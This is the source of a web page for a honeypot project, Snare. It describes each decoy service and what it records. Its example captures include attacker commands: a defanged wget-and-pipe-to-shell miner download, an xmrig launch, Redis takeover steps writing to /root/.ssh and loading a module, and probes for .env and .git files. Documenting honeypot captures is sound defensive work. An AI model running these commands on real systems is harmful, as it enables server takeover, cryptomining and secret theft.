import type { Metadata } from 'next';
import Footer from '@/components/Footer';
import Nav from '@/components/Nav';
import PageHead from '@/components/PageHead';
import ShowMore from '@/components/ShowMore';
import TrapsScene from '@/components/TrapsScene';
import { getStats } from '@/lib/api';

export const metadata: Metadata = { title: 'Traps', description: 'What each Snare trap pretends to be, what it records, and the rules that keep it harmless.' };
export const dynamic = 'force-dynamic';

const WIDE_KEYS = ['ftp', 'smb', 'mssql', 'mqtt', 'docker-tls', 'rdp', 'adb', 'kube-api', 'tr069', 'kubelet', 'memcached', 'mongodb', 'huawei-hg'];
const TRAPS = [
  { key: 'ssh', name: 'SSH', plays: 'A database server with a weak root password.', records: ['every username, password and key offered', 'commands typed in the pretend shell', 'tunnel attempts, which are always refused'], lines: ['$ ssh root@db-prod-03', 'root@db-prod-03:~# cd /tmp; wget hxxp://…', 'root@db-prod-03:~# ./xmrig -o stratum+tcp://…'] },
  { key: 'telnet', name: 'Telnet', plays: 'An old router or camera still listening on port 23.', records: ['the default credentials botnets try', 'busybox checks and droppers'], lines: ['db-prod-03 login: admin', 'Password: admin', '/bin/busybox ECCHI'] },
  { key: 'redis', name: 'Redis', plays: 'An open Redis 7 with no password.', records: ['takeover commands (CONFIG SET dir, SLAVEOF, MODULE LOAD)', 'payloads written as keys'], lines: ['INFO', 'CONFIG SET dir /root/.ssh', 'MODULE LOAD /tmp/exp.so'] },
  { key: 'rpc', name: 'Ethereum RPC', plays: 'A node with two "unlocked" accounts holding 12.4 ETH.', records: ['account enumeration and balance checks', 'unlock passwords tried', 'transactions that try to drain the accounts'], lines: ['eth_accounts', 'personal_unlockAccount(…, "password")', 'eth_sendTransaction → refused'] },
  { key: 'docker', name: 'Docker API', plays: 'A Docker daemon left open to the internet.', records: ['containers and images they try to start (usually miners)', 'attempts to mount the host or run privileged', 'nothing is ever created'], lines: ['GET /version → 24.0.7', 'POST /containers/create {"Image":"alpine"…}', 'Cmd: wget hxxp://…/xmrig.sh | sh'] },
  { key: 'wide', name: 'The wide net', plays: 'Thirteen more doors scanners love: RDP, ADB, FTP, MongoDB, Memcached, Kubernetes, routers and more.', records: ['who knocks, and on which door', 'the first thing they send: a login name, a shell command, an exploit URL'], lines: ['RDP  Cookie: mstshash=administrator', 'ADB  shell: busybox wget hxxp://…', 'FTP  USER anonymous'] },
  { key: 'web', name: 'Web bait', plays: 'An admin panel with .env and .git left exposed.', records: ['secret hunting, exploit kits, logins', 'who took a canary key, so its reuse can be traced'], lines: ['GET /.env → 200', 'GET /.git/config → 200', 'POST /login admin / admin123'] },
];

export default async function Page() {
  const stats = await getStats();
  return (
    <>
      <Nav current="traps" />
      <PageHead pill="The traps" title="They look broken. That's the point.">
        Each trap answers like the real thing for a few seconds. Nothing an attacker sends is ever run, nothing is downloaded, and no connection ever leaves the sensor.
      </PageHead>
      <main className="wrap page-body">
        <figure className="traps-art">
          <TrapsScene counts={stats?.by_trap ?? {}} />
          <figcaption>Four layers of decoys, live. Move your cursor over a frame; it flashes when its trap is hit.</figcaption>
        </figure>
        <ShowMore className="trapdocs" initial={3} step={4} noun="traps">
          {TRAPS.map((t) => (
            <article key={t.key} className="trapdoc">
              <div>
                <span className="count">{stats ? `${(t.key === 'wide' ? WIDE_KEYS.reduce((n, k) => n + (stats.by_trap[k] ?? 0), 0) : stats.by_trap[t.key] ?? 0).toLocaleString('en-US')} sessions in the last 24h` : 'Counts load when the sensor is online'}</span>
                <h2>{t.name}</h2><p>{t.plays}</p>
                <ul>{t.records.map((r) => <li key={r}>{r}</li>)}</ul>
              </div>
              <div className="mini" aria-label={`Example capture from the ${t.name} trap`}>{t.lines.map((l) => <div key={l}>{l}</div>)}</div>
            </article>
          ))}
        </ShowMore>
      </main>
      <Footer />
    </>
  );
}
